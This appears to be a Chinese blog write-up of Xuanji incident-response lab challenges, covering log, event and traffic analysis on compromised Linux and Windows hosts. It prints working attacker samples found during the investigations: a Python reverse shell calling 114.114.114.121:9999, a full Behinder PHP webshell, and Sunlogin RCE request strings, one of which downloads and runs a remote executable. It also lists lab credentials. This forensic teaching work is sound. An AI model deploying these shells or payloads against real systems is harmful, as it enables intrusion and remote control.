-rw-rw----. 1 mysql mysql    42 Aug  1  2023 1.sh
-rw-------. 1 root  root    174 Jan 28 09:23 apache2-stderr---supervisor-07IDMt.log
-rw-------. 1 root  root      0 Jan 28 09:23 apache2-stdout---supervisor-TuEqON.log
-rw-------. 1 root  root    155 Jan 28 09:23 mysql-stderr---supervisor-bUYk83.log
-rw-------. 1 root  root    153 Jan 28 09:23 mysql-stdout---supervisor-mjjTXg.log
-rw-------. 1 root  root      0 Jan 28 09:23 ssh-stderr---supervisor-0NKf1k.log
-rw-------. 1 root  root      0 Jan 28 09:23 ssh-stdout---supervisor-fotO0f.log
srwx------. 1 root  root      0 Jan 28 09:23 supervisor.sock
root@xuanji:/tmp# cd .temp
root@xuanji:/tmp/.temp# ls
libprocesshider
root@xuanji:/tmp/.temp# cd libprocesshider/
root@xuanji:/tmp/.temp/libprocesshider# ls
1.py  Makefile  README.md  processhider.c  shell.py
root@xuanji:/tmp/.temp/libprocesshider# cat 1.py
#!/usr/bin/python3

import socket,subprocess,os,sys, time

pidrg = os.fork()
if pidrg > 0:
        sys.exit(0)

os.chdir("/")
os.setsid()
os.umask(0)
drgpid = os.fork()
if drgpid > 0:
        sys.exit(0)

while 1:
        try:
                sys.stdout.flush()
                sys.stderr.flush()
                fdreg = open("/dev/null", "w")
                sys.stdout = fdreg
                sys.stderr = fdreg
                sdregs=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
                sdregs.connect(("114.114.114.121",9999))
                os.dup2(sdregs.fileno(),0)
                os.dup2(sdregs.fileno(),1)
                os.dup2(sdregs.fileno(),2)
                p=subprocess.call(["/bin/bash","-i"])
                sdregs.close()
        except Exception:
                pass
        time.sleep(2)
```

由此可得

```
flag{109ccb5768c70638e24fb46ee7957e37}

flag{114.114.114.121:9999}
```

# Q3

黑客提权所用的命令 完整路径的md5 flag{md5}

```
find / -perm -4000 2>/dev/null
```

```
root@xuanji:/tmp/.temp/libprocesshider# find / -perm -u+s -type f 2>/dev/null
/bin/mount
/bin/ping
/bin/ping6
/bin/su
/bin/umount
/usr/bin/chfn
/usr/bin/chsh
/usr/bin/find
/usr/bin/gpasswd
/usr/bin/newgrp
/usr/bin/passwd
/usr/bin/sudo
/usr/lib/eject/dmcrypt-get-device
/usr/lib/openssh/ssh-keysign
```

发现find，打渗透一看就知道

```
echo -n "/usr/bin/find" | md5sum

flag{7fd5884f493f4aaf96abee286ee04120}
```

# Q4

黑客尝试注入恶意代码的工具完整路径md5

```
find / -name '.*'
```

查看隐藏文件，其中发现`/opt/.cymothoa-1-beta`

```
root@xuanji:~# cd /opt/.cymothoa-1-beta
root@xuanji:/opt/.cymothoa-1-beta# ls
Makefile  bgrep  bgrep.c  core  cymothoa  cymothoa.c  cymothoa.h  hexdump_to_cstring.pl  payloads  payloads.h  personalization.h  syscall_code.pl  syscalls.txt  udp_server  udp_server.c
```

`cymothoa`是一个后门工具

路径`/opt/.cymothoa-1-beta/cymothoa`

```
flag{087c267368ece4fcf422ff733b51aed9}
```

# Q5

使用命令运行 ./x.xx 执行该文件 将查询的 Exec****** 值 作为flag提交 flag{/xxx/xxx/xxx}

题目指的是运行`1.py`

```
root@xuanji:~# netstat -alntp
Active Internet connections (servers and established)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 0.0.0.0:80              0.0.0.0:*               LISTEN      11/apache2
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      10/sshd
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN      -
tcp        0      1 10.244.33.43:47852      114.114.114.121:9999    SYN_SENT    -
tcp        0      0 10.244.33.43:22         10.244.0.1:64618        ESTABLISHED 393/0
tcp6       0      0 :::22                   :::*                    LISTEN      10/sshd
root@xuanji:~# ls $(which python3) -al
lrwxrwxrwx. 1 root root 9 Mar 23  2014 /usr/bin/python3 -> python3.4
```

```
flag{/usr/bin/python3.4}
```

注：可以专门去学学Linux权限维持

# 第四章 windows实战-emlog

# Q1

通过本地 PC RDP到服务器并且找到黑客植入 shell,将黑客植入 shell 的密码 作为 FLAG 提交

RDP上去，有phpstudy，进入根目录，查看access.log，找到了shell.php，冰蝎木马

```
<?php
@error_reporting(0);
session_start();
    $key="e45e329feb5d925b"; //该密钥为连接密码32位md5值的前16位，默认连接密码rebeyond
	$_SESSION['k']=$key;
	session_write_close();
	$post=file_get_contents("php://input");
	if(!extension_loaded('openssl'))
	{
		$t="base64_"."decode";
		$post=$t($post."");

		for($i=0;$i<strlen($post);$i++) {
    			 $post[$i] = $post[$i]^$key[$i+1&15];
    			}
	}
	else
	{
		$post=openssl_decrypt($post, "AES128", $key);
	}
    $arr=explode('|',$post);
    $func=$arr[0];
    $params=$arr[1];
	class C{public function __invoke($p) {eval($p."");}}
    @call_user_func(new C(),$params);
?>
```

连接密码解一下

```
flag{rebeyond}
```

# Q2

通过本地 PC RDP到服务器并且分析黑客攻击成功的 IP 为多少,将黑客 IP 作为 FLAG 提交

去看access.log去到`C:\phpstudy_pro\Extensions\Apache2.4.39\logs`去看apache的日志

![](./images/04.webp)

可以看到

```
flag{192.168.126.1}
```

# Q3

通过本地 PC RDP到服务器并且分析黑客的隐藏账户名称,将黑客隐藏账户名称作为 FLAG 提交

直接去看到Windows的用户目录

![](./images/05.webp)

```
flag{hacker138$}
```

# Q4

通过本地 PC RDP到服务器并且分析黑客的挖矿程序的矿池域名,将黑客挖矿程序的矿池域名称作为(仅域名)FLAG 提交

看进程并没有什么危险程序和挖矿程序

在hacker138用户桌面看到`Kuang.exe`，通过`pyinstxtractor`反编译得到`Kuang.pyc`（解包查看）

将字节码文件解析成源代码，在里面可以提取到访问的域名

也可以试试放到云沙箱里看看网络连接

放到010里查看

![](./images/06.webp)

```
flag{wakuang.zhigongshanfang.top}
```

# 第四章-windows日志分析

```
服务器场景操作系统 Windows7
服务器账号密码：winlog/winlog123
连接端口为：ip:3389
按照题目提示可以根据系统功能分析，或桌面工具进行辅助分析
注意：远控软件内IP为虚拟IP，如在进行进程中没有找到相关外连，应该是由于连接超时造成的断开了，重启环境服务器或软件即可继续对外发起请求，请见谅
注意：题目中shell如需在本地分析，提前关闭杀毒软件，会被杀掉，非免杀
注意：winlog用户在操作关于系统权限功能时，一定要使用管理员权限打开工具再去执行
如：cmd直接打开则可能无法进行操作系统权限性操作，需右击cmd-使用管理员权限打开，才可以，其它工具也如此

题目描述：
  某台Windows服务器遭到攻击者入侵，管理员查看发现存在大量rdp爆破的请求，攻击者使用了不同位置的IP(此处模拟)，进行爆破并成功，并成功进入了系统，进入系统后又做了其它危害性操作，请根据各题目完成填写
```

既然是Windows日志分析，先要了解一下Windows的日志相关事件

核心安全监控事件

| 事件ID | 类别 | 中文说明 | 威胁等级 | 常见攻击场景 |
| --- | --- | --- | --- | --- |
| **4624** | 登录 | 账户登录成功 | 低 | 正常登录，关注异常时间/地点 |
| **4625** | 登录 | 账户登录失败 | **高** | 暴力破解、密码猜测 |
| **4672** | 权限 | 授予特殊权限 | **高** | 权限提升、提权攻击 |
| **4688** | 进程 | 创建新进程 | 中 | 恶意软件执行、横向移动 |
| **4697** | 服务 | 安装新服务 | **高** | 持久化后门、恶意服务 |
| **4698** | 任务 | 创建计划任务 | **高** | 持久化、定时执行 |
| **4720** | 账户 | 创建用户账户 | **高** | 后门账户创建 |
| **4728** | 账户 | 用户添加到管理员组 | **高** | 权限提升 |
| **4768** | 认证 | Kerberos TGT请求 | 中 | Kerberos攻击（黄金票据） |
| **4781** | 常规 | 账户的名称已更改 | 中 |  |

账户与登录事件

| 事件ID | 类别 | 中文说明 | 关键字段 |
| --- | --- | --- | --- |
| **4624** | 登录成功 | 成功登录 | LogonType, IP, 账户名 |
| **4625** | 登录失败 | 失败登录 | 原因代码, 账户名, IP |
| **4634** | 注销 | 账户注销 | Logon ID |
| **4648** | 显式登录 | RunAs执行 | 进程名, 目标账户 |
| **4776** | NTLM认证 | 凭据验证 | 工作站名, 错误码 |

权限与变更事件

| 事件ID | 类别 | 中文说明 | 调查重点 |
| --- | --- | --- | --- |
| **4672** | 特殊权限 | 授予特权 | SeDebugPrivilege等高危特权 |
| **4720** | 账户创建 | 新建用户 | 创建者, 新账户名 |
| **4728** | 组添加 | 加管理员组 | 操作用户, 目标用户 |
| **4732** | 本地组 | 加本地组 | 组名, 用户名 |
| **4719** | 策略变更 | 审核策略修改 | 攻击者可能关闭日志 |

进程与执行事件

| 事件ID | 类别 | 中文说明 | 恶意指标 |
| --- | --- | --- | --- |
| **4688** | 进程创建 | 新进程启动 | 可疑路径, 父进程异常 |
| **4698** | 计划任务 | 创建定时任务 | 可疑任务名, 执行内容 |
| **4697** | 服务安装 | 安装服务 | 服务名, 服务路径异常 |
| **4104** | PowerShell | 脚本执行 | 脚本块内容, 编码命令 |

文件与对象访问

| 事件ID | 类别 | 中文说明 | 敏感操作 |
| --- | --- | --- | --- |
| **4663** | 文件访问 | 访问对象 | SAM文件, 密码文件访问 |
| **4657** | 注册表 | 修改注册表 | Run键, 服务键修改 |
| **4660** | 文件删除 | 删除文件 | 日志文件被删除 |

登录类型速查（Logon Type）

| 类型 | 说明 | 常见场景 |
| --- | --- | --- |
| **2** | 交互式登录 | 控制台登录 |
| **3** | 网络登录 | SMB共享, RPC调用 |
| **5** | 服务登录 | 服务启动 |
| **7** | 解锁屏幕 | 工作站解锁 |
| **10** | 远程交互 | RDP远程桌面 |

# Q1

1. 审计桌面的logs日志，定位所有扫描IP，并提交扫描次数

将桌面的logs文件复制到我们的kali上，利用awk命令

```
┌──(root㉿kali)-[/home/kali/Desktop/XuJi]
└─# cut access.log  -d - -f 1 |uniq -c |sort -rn |head -100

   2893 192.168.150.67
   2227 192.168.150.67
   1196 192.168.150.67
    219 192.168.150.1
    157 192.168.150.1
    132 192.168.150.1
     74 127.0.0.1
     65 127.0.0.1
     54 192.168.150.33
     18 127.0.0.1
     15 192.168.150.67
      6 127.0.0.1
      4 192.168.150.1
      4 192.168.150.1
      2 192.168.150.1
      2 192.168.150.1
      2 127.0.0.1
      1 192.168.150.60
      1 192.168.150.1
      1 192.168.150.1
      1 192.168.150.1
      1 192.168.150.1
      1 127.0.0.1
      1 127.0.0.1
      1 127.0.0.1
      1 127.0.0.1
```

可以看到有这些ip访问过

192.168.150.1的访问日志，其访问的路径都是public下的一些目录，属于正常访问，而192.168.150.60 只有一次 也可以排除

总的IP次数

```
192.168.150.67   6331次
192.168.150.33   54次
```

```
flag{6385}
```

# Q2

1. 审计相关日志，提交rdp被爆破失败次数

也就是登陆失败的，关注事件ID（4625），打开Windows的事件查看器（`eventvmr.msc`）

安全->筛选当前日志，关注事件4625，看到事件数2594

![](./images/07.webp)

```
flag{2594}
```

# Q3

1. 审计相关日志，提交成功登录rdp的远程IP地址，多个以&连接,以从小到大顺序排序提交

即远程登陆成功事件嘛就是，关注事件ID4624，利用筛选器查看事件详细就可以看到具体IP

202个事件有些多了手查不太好找，后面干脆关注事件4648显式登陆

![](./images/08.webp)

最后搜集出ip（已筛选）

```
192.168.150.1
192.168.150.178
192.168.150.128
```

```
flag{192.168.150.1&192.168.150.128&192.168.150.178}
```

# Q4&5

1. 提交黑客创建的隐藏账号
2. 提交黑客创建的影子账号

`lusrmgr.msc`打开本地用户组

`lusrmgr.msc` 是 **Windows 本地用户和组管理控制台工具**，用于管理本地计算机上的用户账户和组

![](./images/09.webp)

```
flag{hacker$}
```

影子账号

```
flag{hackers$}
```

| 类型 | 定义 | 特点 | 检测难度 |
| --- | --- | --- | --- |
| **隐藏账号** | 使用特殊技巧使账号在部分界面不可见 | 图形界面隐藏，命令行可见 | 较低 |
| **影子账号** | 完全克隆现有管理员账户的SID | 与原账户几乎完全相同 | **极高** |

## 法2

关注事件ID4720，专门记录用户创建的事件，当新用户被创建时，就会自动生成一个带有此ID条目的日志，详细记录此用户的信息

## 法3

通过regedit打开注册表编辑器，找到注册表地址`HKEY_LOCAL_MACHINE\SAM\SAM\Domains\Account\Users\Names`

可以通过对比此用户管理工具，若找不到可能就是隐藏用户

# Q6&7&8

1. 提交远程shell程序的连接IP+端口，以IP:port方式提交
2. 黑客植入了一个远程shell，审计相关进程和自启动项提交该程序名字
3. 黑客使用了计划任务来定时执行某shell程序，提交此程序名字

```
netstat -ano
```

首先来查看当前系统下的所有网络连接

![](./images/10.webp)

但是感觉没有

利用msconfig看一下启动项

`msconfig`（系统配置实用程序）是 **Windows 系统启动和服务的配置管理工具**，用于管理系统的启动项、服务、引导选项等

![](./images/11.webp)

发现可疑exe程序

或者直接去搜索计划任务

![](./images/12.webp)

也可以发现`xiaowei.exxe`这么写后缀估计是为了不被后缀检测杀掉

路径`C:\Windows\system64\systemWo`

放到微步云沙箱分析一下

![](./images/13.png)

![](./images/14.webp)

```
flag{185.117.118.21:4444}
```

黑客植入了一个远程shell，审计相关进程和自启动项提交该程序名字

前面已经得到

```
flag{xiaowei.exe}
```

黑客使用了计划任务来定时执行某shell程序，提交此程序名字

查看计划任务

![](./images/15.png)

可以看到每天的23::07会下载exe，点击操作可以看到绝对路径

![](./images/16.png)

```
flag{download.bat}
```

# 第四章 windows实战-wordpress

```
简介
第四章 windows实战-wordpress
rdp 端口 3389
administrator xj@123456
```

# Q1

请提交攻击者攻击成功的第一时间，格式：flag{YY:MM:DD hh:mm:ss}

日志路径

`C:\phpstudy_pro\Extensions\Nginx1.15.11\logs\access.log`

![](./images/17.webp)

可以看到有很多404的，大多都是在进行目录遍历

![](./images/18.webp)

但是他好像是按照黑客登陆进就算第一次攻击成功的，锁定`login.php`

```
192.168.141.55 - - [29/Apr/2023:22:44:32 +0800] "GET /manage/login.php?referer=http%3A%2F%2F192.168.141.188%2Fmanage%2F HTTP/1.1" 200 7224 "-" "Mozilla/5.0
```

```
flag{2023:04:29 22:45:23}
```

# Q2

请提交攻击者的浏览器版本 flag{Firgfox/2200}

日志里看到指纹

```
flag{Firefox/110.0}
```

# Q3

请提交攻击者目录扫描所使用的工具名称

![](./images/19.webp)

```
flag{Fuzz Faster U Fool}
```

# Q4

找到攻击者写入的恶意后门文件，提交文件名（完整路径）

可以直接用D盾秒一下

但是上面我们从日志中也可以看到恶意后门文件就是`.x.php`，在主机上找到绝对路径即可

看文件里面也有一句话木马

```
flag{C:\phpstudy_pro\WWW\.x.php}
```

# Q5

找到攻击者隐藏在正常web应用代码中的恶意代码，提交该文件名（完整路径）

D盾直接扫出来了

![](./images/20.webp)

```
flag{C:\phpstudy_pro\WWW\usr\themes\default\post.php}
```

# Q6

请指出可疑进程采用的自动启动的方式，启动的脚本的名字 flag{1.exe}

在目录Windows下

![](./images/21.webp)

将`360.exe`放到微步云沙箱看看

![](./images/22.webp)

同时同目录下`x.bat`文件内容

```
C:\Windows\360.exe
```

确实是启动`360.exe`

```
flag{x.bat}
```

# 第四章 windows实战-向日葵

# Q1

通过本地 PC RDP到服务器并且找到黑客首次攻击成功的时间为 为多少,将黑客首次攻击成功的时间为 作为 FLAG 提交(2028-03-26 08:11:25.123)

向日葵是一款远程软件，找到其日志

向日葵本身就具有漏洞RCE

```
/check?cmd=ping..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2Fwindows%2Fsystem32%2FWindowsPowerShell%2Fv1.0%2Fpowershell.exe+whoami
```

日志位置：`C:\Program Files\Oray\SunLogin\SunloginClient\log`

![](./images/23.webp)

```
2024-03-26 10:16:25.585 - Info - [Acceptor][HTTP] new RC HTTP connection 192.168.31.45:64247, path: /check?cmd=ping..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2Fwindows%2Fsystem32%2FWindowsPowerShell%2Fv1.0%2Fpowershell.exe+whoami, version: HTTP/1.1
```

最早记录

```
flag{2024-03-26 10:16:25.585}
```

# Q2

通过本地 PC RDP到服务器并且找到黑客攻击的 IP 为多少,将黑客攻击 IP 作为 FLAG 提交

根据上面的那个日志就可以看到了

```
flag{192.168.31.45}
```

# Q3

通过本地 PC RDP到服务器并且找到黑客托管恶意程序 IP 为,将黑客托管恶意程序 IP 作为 FLAG 提交

跟进日志（也可尝试全局搜索exe）

```
2024-03-26 10:31:07.576	- Info  -	[Acceptor][HTTP] new RC HTTP connection 192.168.31.45:49329, path: /check?cmd=ping..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2Fwindows%2Fsystem32%2FWindowsPowerShell%2Fv1.0%2Fpowershell.exe+certutil+-urlcache+-split+-f+http%3A%2F%2F192.168.31.249%2Fmain.exe, version: HTTP/1.1
```

下载并执行了恶意程序`main.exe`，可以看到IP

```
flag{192.168.31.249}
```

# Q4

找到黑客解密 DEC 文件,将黑客DEC 文件的 md5 作为 FLAG 提交

这个有点难绷了，在`C:/Windwos/System32`有一个`qq.txt`加群下载文件，没看wp找了好久找不到。。。。

![](./images/24.webp)

然后群里有一个`DEC.pem`文件

计算一下文件的md5，也可以直接用Windows命令看`certutil -hashfile .\DEC.pem MD5`

```
flag{5ad8d202f80202f6d31e077fc9b0fc6b}
```

# Q5

通过本地 PC RDP到服务器并且解密黑客勒索软件,将桌面加密文件中关键信息作为 FLAG 提交

桌面上就有加密文件

```
N2xTZ2Bsn2Y5lve7KZ36bgsFjqncBs55VO0zkeEIr5Iga/kbegA0BAstotBWnZ16+trNfkzl3apUobodMkC8covEo22p+kWAyVjMRyJ98EQ4Pspr/Y5HIuH0xuvPa82j7b0AMJHkyd2viuymI/mrxjJk2X0xlEE4YVioMLd22+w=

Your files have been encrypted

0sWK8adKSGh1Xaxo6n1mZFoyNDYVokXwkBhxnzxU+MEJIV44u48SdOiFzWLn849hObaP6z26lLtMnXaDUnAPuMh+nF2hw9RoAsur7KYxE8/iY/y4jOEBsHT5wvQldcNfntrDyMUCvrWTUHl2yapUmaIIf2rZsNsqMVJ9puZzp58+FJmulyC7R1C2yoP1jHhsdOkU7htbzUWWsm2ybL+eVpXTFC+i6nuEBoAYhv2kjSgL8qKBFsLKmKQSn/ILRPaRYDFP/srEQzF7Y4yZa4cotpFTdGUVU547Eib/EaNuhTyzgOGKjXl2UYxHM/v0c3lgjO7GDA9eF3a/BBXPAgtK126lUfoGK7iSAhduRt5sRP4=
```

[RSA](https://try8.cn/tool/cipher/rsa)加[AES](https://the-x.cn/cryptography/Aes.aspx)进行在线解密

![](./images/25.webp)

```
flag{EDISEC_15c2e33e-b93f-452c-9523-bbb9e2090cd1}
```

# 第五章 Windows 实战-evtx 文件分析

附件题，免费嘿嘿[色]

`.evtx` 是 **Windows 事件日志文件格式**，全称 **Windows Event Log**。用于存储系统、安全、应用程序等各类事件记录

默认存储位置：`C:\Windows\System32\winevt\Logs\`

**主要日志文件**

| 文件名 | 说明 | 内容 |
| --- | --- | --- |
| **Security.evtx** | 安全日志 | 登录、权限变更、审核事件 |
| **System.evtx** | 系统日志 | 服务、驱动、系统事件 |
| **Application.evtx** | 应用程序日志 | 应用程序相关事件 |
| **Setup.evtx** | 安装日志 | 系统安装、更新事件 |
| **ForwardedEvents.evtx** | 转发事件 | 从其他计算机收集的事件 |

**其他常见日志**：

- `Microsoft-Windows-PowerShell%4Operational.evtx` – PowerShell操作日志
- `Windows PowerShell.evtx` – PowerShell脚本执行日志
- `Microsoft-Windows-Windows Defender%4Operational.evtx` – Defender日志
- `Microsoft-Windows-TerminalServices%4Operational.evtx` – RDP日志

# Q1

1.将黑客成功登录系统所使用的IP地址作为Flag值提交

直接关注事件ID（4648）显式登陆，排除掉127.0.0.1的

或者筛选安全事件4624，找最早登录的

![](./images/26.png)

```
flag{192.168.36.133}
```

# Q2

2.黑客成功登录系统后修改了登录用户的用户名，将修改后的用户名作为Flag值提交

筛选安全日志ID4781，账户名称已更改

**OldTargetUserName**：Administrator

**NewTargetUserName**：Adnimistartro

```
flag{Adnimistartro}
```

# Q3

3.黑客成功登录系统后成功访问了一个关键位置的文件，将该文件名称（文件名称不包含后缀）作为Flag值提交

寻找日志事件4663，尝试访问对象检测未经授权访问文件和文件夹的行为

筛选完不多，也只有这一个，说明就是这个

![](./images/27.webp)

```
flag{SCHEMA}
```

# Q4

4.黑客成功登录系统后重启过几次数据库服务，将最后一次重启数据库服务后数据库服务的进程ID号作为Flag值提交

看到应用的日志文件，筛选mysql

定位到最后一次启动数据库，进程为8820

![](./images/28.webp)

```
flag{8820}
```

# Q5

5.黑客成功登录系统后修改了登录用户的用户名并对系统执行了多次重启操作，将黑客使用修改后的用户重启系统的次数作为Flag值提交

**系统重启事件** – **事件ID 1074**：计算机开机、关机、重启的时间、原因、注释

注意计算机为`WIN-B1B1T3K57G9`，成对找

![](./images/29.webp)

```
flag{3}
```

# 第五章 linux实战-CMS01

下载文件是ssh私钥，finalshell直接连接选用加入私钥连接即可

# Q1

通过本地 PC SSH到服务器并且分析黑客的 IP 为多少,将黑客 IP 作为 FLAG 提交

查看日志服务，服务器不是apache也不是nginx，看到是secure日志

所在路径：`/var/log/secure`

通过查看发现IP位于第11列，利用`awk`锁定ip，查看登陆成功的IP

```
[root@ip-10-0-10-1 log]# grep "Accepted " /var/log/secure | awk '{print $11}' | sort | uniq -c | sort -nr
      3 192.168.20.1
      2 36.7.107.206
      1 223.98.108.113
      1 192.168.52.1
      1 127.0.0.1
```

尝试登陆次数最多的IP

```
flag{192.168.20.1}
```

## 法2

也可通过读取Web访问日志文件

```
cat /www/wwwlogs/access.log | cut -d" " -f1 | sort | uniq -c
```

根据访问记录锁定黑客IP

```
[root@ip-10-0-10-1 log]# cat /www/wwwlogs/access.log | cut -d" " -f1 | sort | uniq -c
    456 127.0.0.1
    114 192.168.20.1
```

# Q2

通过本地 PC SSH到服务器并且分析黑客修改的管理员密码(明文)为多少,将黑客修改的管理员密码(明文) 作为 FLAG 提交

既然是CMS框架，存放位置锁定为`/www/wwwroot`目录下，通过查看配置文件`/www/wwwroot/127.0.0.1/lib/config.inc.php`

得到数据库连接信息

```
/** 数据库设置 */
define('SQLDEBUG',0);
define('DB','kaoshi');//MYSQL数据库名
define('DH','127.0.0.1');//MYSQL主机名，不用改
define('DU','kaoshi');//MYSQL数据库用户名
define('DP','5Sx8mK5ieyLPb84m');//MYSQL数据库用户密码
define('DTH','x2_');//系统表前缀，不用改
```

连接数据库查找信息即可

```
[root@ip-10-0-10-1 lib]# mysql -h 127.0.0.1 -u kaoshi -p5Sx8mK5ieyLPb84m
mysql: [Warning] Using a password on the command line interface can be insecure.
Welcome to the MySQL monitor.  Commands end with ; or \g.
Your MySQL connection id is 2
Server version: 5.7.44-log Source distribution

Copyright (c) 2000, 2023, Oracle and/or its affiliates.

Oracle is a registered trademark of Oracle Corporation and/or its
affiliates. Other names may be trademarks of their respective
owners.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

mysql> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| kaoshi             |
+--------------------+
2 rows in set (0.00 sec)

mysql> use kaoshi
Database changed
mysql> show tables;
+---------------------+
| Tables_in_kaoshi    |
+---------------------+
| x2_answer           |
| x2_app              |
| x2_area             |
| x2_ask              |
| x2_attach           |
| x2_attachtype       |
| x2_basic            |
| x2_block            |
| x2_category         |
| x2_cequeue          |
| x2_certificate      |
| x2_city             |
| x2_cityarea         |
| x2_cnttouser        |
| x2_comment          |
| x2_config           |
| x2_consumelog       |
| x2_content          |
| x2_coupon           |
| x2_course           |
| x2_coursesubject    |
| x2_docfloder        |
| x2_dochistory       |
| x2_docs             |
| x2_examhistory      |
| x2_exams            |
| x2_examsession      |
| x2_exercise         |
| x2_favor            |
| x2_feedback         |
| x2_knows            |
| x2_log              |
| x2_module           |
| x2_module_fields    |
| x2_navs             |
| x2_openbasics       |
| x2_opencourse       |
| x2_orders           |
| x2_poscontent       |
| x2_position         |
| x2_progress         |
| x2_province         |
| x2_quest2knows      |
| x2_questionanalysis |
| x2_questionrows     |
| x2_questions        |
| x2_questype         |
| x2_record           |
| x2_recorddata       |
| x2_reply            |
| x2_sections         |
| x2_seminar          |
| x2_seminar_content  |
| x2_seminar_elem     |
| x2_seminar_layout   |
| x2_seminar_tpls     |
| x2_session          |
| x2_subject          |
| x2_user             |
| x2_user_group       |
| x2_wxlogin          |
+---------------------+
61 rows in set (0.00 sec)

mysql> select * from x2_user_group;
+---------+--------------+---------------+---------------+------------+--------------------+--------------+
| groupid | groupname    | groupmoduleid | groupdescribe | groupright | groupmoduledefault | groupdefault |
+---------+--------------+---------------+---------------+------------+--------------------+--------------+
|       1 | 管理员       |             1 | 管理员        |            |                  1 |            0 |
|       8 | 普通用户     |             9 | 普通用户      |            |                  0 |            1 |
|       9 | 教师         |            12 | 教师          |            |                  0 |            0 |
+---------+--------------+---------------+---------------+------------+--------------------+--------------+
3 rows in set (0.00 sec)

# 本文作者： gddFeng @🎐清风.
# 本文链接： http://blog.gddfeng.com/靶场练习/玄机/应急响应/第五章/第五章-linux实战-cms01/
# 版权声明： 本站所有文章除特别声明外，均采用 (CC)BY-NC-SA 许可协议。转载请注明出处！

mysql> select * from x2_user;
+--------+------------+-------------+-----------------+----------------+----------------------------------+----------+----------------+-------------+-------------+----------------+-------------+--------------+------------+------------------------------------------------------------------------------------------------------------------------------+--------------------+--------------+----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------+-------------+------------+-----------+-------------+---------------------------------------------------------+------------+------------+
| userid | useropenid | userunionid | username        | useremail      | userpassword                     | usercoin | userregip      | userregtime | userlogtime | userverifytime | usergroupid | usermoduleid | useranswer | manager_apps                                                                                                                 | usertruename       | normal_favor | teacher_subjects                                                                                                                                                                             | userprofile | usergender | userphone | useraddress | userphoto                                               | userstatus | normal_sfz |
+--------+------------+-------------+-----------------+----------------+----------------------------------+----------+----------------+-------------+-------------+----------------+-------------+--------------+------------+------------------------------------------------------------------------------------------------------------------------------+--------------------+--------------+----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------+-------------+------------+-----------+-------------+---------------------------------------------------------+------------+------------+
|      1 |            | NULL        | peadmin         | 958074@163.com | f6f6eb5ace977d7e114377cc7098b7e3 |      279 | 127.0.0.1      |  1471795200 |           0 |           NULL |           1 |            0 | NULL       | a:7:{i:0;s:4:"user";i:1;s:7:"content";i:2;s:4:"exam";i:3;s:8:"document";i:4;s:6:"course";i:5;s:4:"bank";i:6;s:8:"autoform";} | 111111111111111111 |              |                                                                                                                                                                                              |             | 男         |           | 信息部      | files/attach/images/content/20230802/16909740072788.jpg |          3 |            |
|      2 |            | NULL        | 教师管理员      | 958074@126.com | 96e79218965eb72c92a549dd5a330112 |       98 | 127.0.0.1      |  1471795200 |           0 |           NULL |           9 |            0 | NULL       |                                                                                                                              | 213123             |              | a:14:{i:0;s:2:"13";i:1;s:2:"12";i:2;s:1:"5";i:3;s:1:"4";i:4;s:1:"3";i:5;s:1:"1";i:6;s:1:"2";i:7;s:2:"17";i:8;s:2:"15";i:9;s:2:"16";i:10;s:2:"18";i:11;s:2:"19";i:12;s:2:"20";i:13;s:2:"21";} | 77777       |            |           |             |                                                         |          3 |            |
|      3 |            |             | zgsf            | zgsf@Admin.com | af0c68603004a1b5af4d87a71a813057 |        0 | 192.168.20.131 |  1709795218 |           0 |              0 |           8 |            0 |            |                                                                                                                              |                    |              |                                                                                                                                                                                              |             |            |           |             |                                                         |          0 |            |
|      4 |            |             | zgsfAdmin       | zgsf@zgsf.com  | ed2b3e3ce2425550d8bfdea8b80cc89a |        0 | 192.168.20.131 |  1709796233 |           0 |              0 |           8 |            0 |            |                                                                                                                              |                    |              |                                                                                                                                                                                              |             |            |           |             |                                                         |          0 |            |
+--------+------------+-------------+-----------------+----------------+----------------------------------+----------+----------------+-------------+-------------+----------------+-------------+--------------+------------+------------------------------------------------------------------------------------------------------------------------------+--------------------+--------------+----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------+-------------+------------+-----------+-------------+---------------------------------------------------------+------------+------------+
4 rows in set (0.00 sec)
```

pedadmin 是管理员，解MD5所以得到

```
flag{Network@2020}
```

# Q3

通过本地 PC SSH到服务器并且分析黑客第一次Webshell的连接URL为多少,将黑客第一次Webshell的连接URL作为 FLAG 提交(无需域名flag{xxx.php?abc-app-upload})

分析流量包，在服务器上有一个流量包，查找http，跟踪http流（可通过黑客IP进行筛选出来）

![](./images/30.webp)

蚁剑流量特征

```
flag{index.php?user-app-register}
```

# Q4

通过本地 PC SSH到服务器并且分析黑客Webshell连接密码多少,将黑客Webshell连接密码 作为 FLAG 提交

根据上面那个流量包可以很容易看出连接密码

```
flag{Network2020}
```

# Q5

通过本地 PC SSH到服务器并且分析黑客使用的后续上传的木马文件名称为多少,将黑客使用的后续上传的木马文件名称 作为 FLAG 提交

回看流量，筛选http流发现

![](./images/31.webp)

在`index.php?user-app-register`后有很多的`version2.php`

通过查看此流量

![](./images/32.webp)

是在`index.php`出传入的具有明显的冰蝎木马特征，即后续上传的木马

```
flag{version2.php}
```

# Q6

通过本地 PC SSH到服务器并且分析黑客隐藏的flag2,将黑客使隐藏的flag2 作为 FLAG 提交

通过查看历史命令

```
[root@ip-10-0-10-1 ~]# history
    1  systemctl disable firewalld
   ·························
   95  vim  alinotify.php
   96  cat /etc/shadow
   97  who
   98  w
   99  history
  100  useradd flag3{5LourqoFt5d2zyOVUoVPJbOmeVmoKgcy6OZ}
  101  env
  102  $flag3 = [root@web-server .api]# useradd flag3{5LourqoFt5d2zyOVUoVPJbOmeVmoKgcy6OZ}
  103  useradd: invalid user name 'flag3{5LourqoFt5d2zyOVUoVPJbOmeVmoKgcy6OZ}'
  104  $flag3 = flag{5LourqoFt5d2zyOVUoVPJbOmeVmoKgcy6OZ}
  ··························
